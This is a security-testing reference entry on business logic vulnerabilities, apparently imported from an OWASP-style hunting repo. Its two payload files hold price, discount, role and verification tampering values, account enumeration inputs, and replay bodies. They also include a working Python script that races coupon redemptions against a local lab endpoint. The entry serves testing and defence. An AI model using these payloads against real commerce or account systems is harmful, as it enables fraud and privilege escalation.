<!-- status: done -->
## WEB-HUNT-41 · Business Logic Vulnerabilities {#web-hunt-41}

> **Source — OWASP-Hunting v1.0.2** · repo category `Business-Logic` · group *Config & design*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-LOG-01 · Business Logic](#web-log-01)

### In plain English [SRB]
The intended workflow is abused with valid requests — skipping steps, manipulating price/quantity, replaying — in ways the code never anticipated.

### Description
Business logic vulnerabilities are flaws in the design and implementation of an application that allow an attacker to elicit unintended behavior. These vulnerabilities occur when the application's legitimate processing flow can be used in a way that results in a negative consequence to the organization.

### Common Issues
- Insufficient workflow validation
- Price manipulation
- Quantity manipulation
- Race conditions
- Bypassing business rules
- Abuse of functionality
- Lack of rate limiting

### Common Attack Vectors
- Payment processing
- Discount/coupon systems
- Account creation/management
- Transaction processing
- File upload limits
- Resource allocation

### Testing Approach
Understand the application's business logic and test for ways to manipulate or bypass intended workflows and rules.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>business-logic-payloads.txt</code> — 46 lines [OWASP-Hunting]</summary>

~~~~text
# Business Logic Testing Payloads

# Price manipulation
price=-1
price=0
price=0.01
amount=-1000
quantity=-5

# Discount abuse
discount=100
discount=999
coupon=UNLIMITED
promo_code=TEST999

# Race condition payloads
# Send multiple simultaneous requests to:
POST /transfer (with same account balance)
POST /redeem (with same coupon code)
POST /purchase (with same limited item)

# Workflow bypass attempts
step=1
step=3
skip_step=true
status=completed
payment_status=paid

# Account enumeration
username=admin
username=administrator
username=test
email=admin@example.com
reset_token=00000000-0000-0000-0000-000000000000

# Rate limiting tests
# Send 1000 requests in 1 second
# Send 100 login attempts
# Send 50 password reset requests

# Authentication bypass patterns
2fa_enabled=false
verified=true
is_admin=true
role=admin
skip_verification=true
~~~~

</details>

<details class="payloads"><summary><code>workflow-race-payloads.txt</code> — 58 lines [OWASP-Hunting]</summary>

~~~~text
# Business Logic and Race Condition Payloads
# Synthetic balances/items only. JSON lines are independent request-body replacements.

# Idempotency replay / conflicting bodies
Idempotency-Key: logic-lab-replay-01
{"sku":"logic-lab-item","quantity":1,"currency":"USD","requestMarker":"logic-idempotent-control"}
{"sku":"logic-lab-item","quantity":2,"currency":"USD","requestMarker":"logic-idempotent-conflict"}

# Single-use coupon / inventory / synthetic balance
{"couponCode":"LOGIC_SINGLE_USE","cartId":"logic-cart-a","requestMarker":"logic-race-coupon"}
{"sku":"logic-last-item","cartId":"logic-cart-a","quantity":1,"requestMarker":"logic-stock-a"}
{"sku":"logic-last-item","cartId":"logic-cart-b","quantity":1,"requestMarker":"logic-stock-b"}
{"fromAccount":"logic-wallet-a","toAccount":"logic-wallet-b","credits":7,"requestMarker":"logic-balance-first"}
{"fromAccount":"logic-wallet-a","toAccount":"logic-wallet-c","credits":7,"requestMarker":"logic-balance-second"}

# Two-request coupon race; local fixture, no automatic retries
import os, threading, urllib.request
from concurrent.futures import ThreadPoolExecutor
logic_gate = threading.Barrier(2)
def logic_redeem_once(index):
    logic_body = b'{"couponCode":"LOGIC_SINGLE_USE","cartId":"logic-cart-a"}'
    logic_request = urllib.request.Request('http://127.0.0.1:8080/api/logic-lab/redeem', data=logic_body, headers={'Content-Type': 'application/json', 'Cookie': os.environ['LOGIC_LAB_COOKIE']}, method='POST')
    logic_gate.wait(timeout=3)
    with urllib.request.urlopen(logic_request, timeout=3) as logic_response:
        return index, logic_response.status, logic_response.read(2048)
with ThreadPoolExecutor(max_workers=2) as logic_pool:
    print(list(logic_pool.map(logic_redeem_once, range(2))))

# Workflow step skipping
POST /api/logic-lab/orders/logic-order-a/confirm HTTP/1.1
POST /api/logic-lab/refunds/logic-refund-a/complete HTTP/1.1
POST /api/logic-lab/onboarding/complete HTTP/1.1
{"workflowId":"logic-workflow-a","step":"complete","completedSteps":[]}
{"orderId":"logic-order-a","status":"confirmed","paymentStatus":"paid"}

# Price / currency / quote binding
{"sku":"logic-catalog-item","quantity":1,"unitPrice":"0.01","currency":"USD"}
{"sku":"logic-catalog-item","quantity":1,"total":"0.00","currency":"JPY"}
{"sku":"logic-catalog-item","quantity":1,"discountAmount":"999.00","currency":"USD"}
{"cartId":"logic-cart-a","quoteId":"logic-quote-for-cart-b"}
{"cartId":"logic-cart-a","quoteId":"logic-expired-quote"}

# Decimal / quantity coercion
{"sku":"logic-decimal-item","quantity":1,"unitPrice":"1e-2","currency":"USD"}
{"sku":"logic-decimal-item","quantity":"1","unitPrice":"1.005","currency":"USD"}
{"sku":"logic-decimal-item","quantity":0.5,"unitPrice":"2.00","currency":"USD"}
{"sku":"logic-decimal-item","quantity":"-0","unitPrice":"2.00","currency":"USD"}

# Cancellation / entitlement / refund / loyalty replay
{"orderId":"logic-order-a","action":"cancel","requestMarker":"logic-cancel-control"}
{"orderId":"logic-order-a","action":"redeemEntitlement","requestMarker":"logic-redeem-control"}
{"orderId":"logic-refundable-order","refundCredits":3,"requestMarker":"logic-refund-once"}
{"eventId":"logic-loyalty-event-a","creditPoints":2,"requestMarker":"logic-points-once"}

# Cross-step resource binding
{"validatedResourceId":"logic-resource-a","confirmedResourceId":"logic-resource-b"}
{"workflowId":"logic-workflow-a","confirmationFor":"logic-workflow-b"}
{"cartId":"logic-cart-a","shippingQuoteId":"logic-cart-b-shipping"}
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Business-Logic` (README + business-logic-payloads.txt, workflow-race-payloads.txt), MIT-licensed. Cross-ref: WEB-LOG-01 · Business Logic.
